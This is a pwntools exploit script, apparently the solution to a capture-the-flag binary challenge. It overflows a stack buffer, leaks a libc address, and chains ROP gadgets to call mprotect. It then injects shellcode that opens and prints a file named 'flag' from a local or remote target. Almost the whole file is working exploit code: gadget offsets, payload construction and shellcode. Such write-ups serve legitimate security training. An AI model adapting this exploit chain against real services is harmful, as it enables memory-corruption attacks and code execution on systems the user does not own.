from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    syscall_pop2 = 0x4012FA
    get_addr_to_rax = 0x401130
    mov_rdi_rax_puts = 0x4012B0
    reread = 0x401293
    payload = b'123113'
    sla(b'hey hey what are you doing here?\n', payload)
    payload = b'\x00' * 0x70 + p(0x404800) + p(get_addr_to_rax) + p(mov_rdi_rax_puts)
    sla(b'I say STOP doing this!\n', payload)
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x2045c0
    log.info(f"Leaked libc {hex(libc.address)}")
    pop_rax = libc.address + 0xdd237
    pop_rsi = libc.address + 0x110a7d
    pop_rdi = libc.address + 0x10f78b
    add_rax_rdx = libc.address + 0x8334a
    pop_rdx_xor_eax_eax_pop_rbx_pop_r12_pop_r13_pop_rbp_ret = libc.address + 0xb503c
    payload = b'\x00' * 0x70 + p(0x404800) + p(pop_rdx_xor_eax_eax_pop_rbx_pop_r12_pop_r13_pop_rbp_ret)
    payload += p(7) + p(0) * 4 + p(pop_rdi) + p(0x404000) + p(pop_rsi) + p(0x1000) + p(pop_rax)
    payload += p(0xa - 7)
    payload += p(add_rax_rdx)
    payload += p(syscall_pop2) + p(0) * 2
    payload += p(0x404890)
    payload += asm('''
                    mov rax, 0
                    mov rdi, rax
                    mov rsi, 0x4048aa
                    mov rdx, 0x800
                    syscall
                   ''')
    sl(payload)
    payload = asm(shellcraft.open("flag", 0) + shellcraft.read("rax", 0x404400, 0x100) + shellcraft.write(1, 0x404400, 0x100))
    pause()
    sl(payload)
    check()

if __name__ == "__main__":
    main()
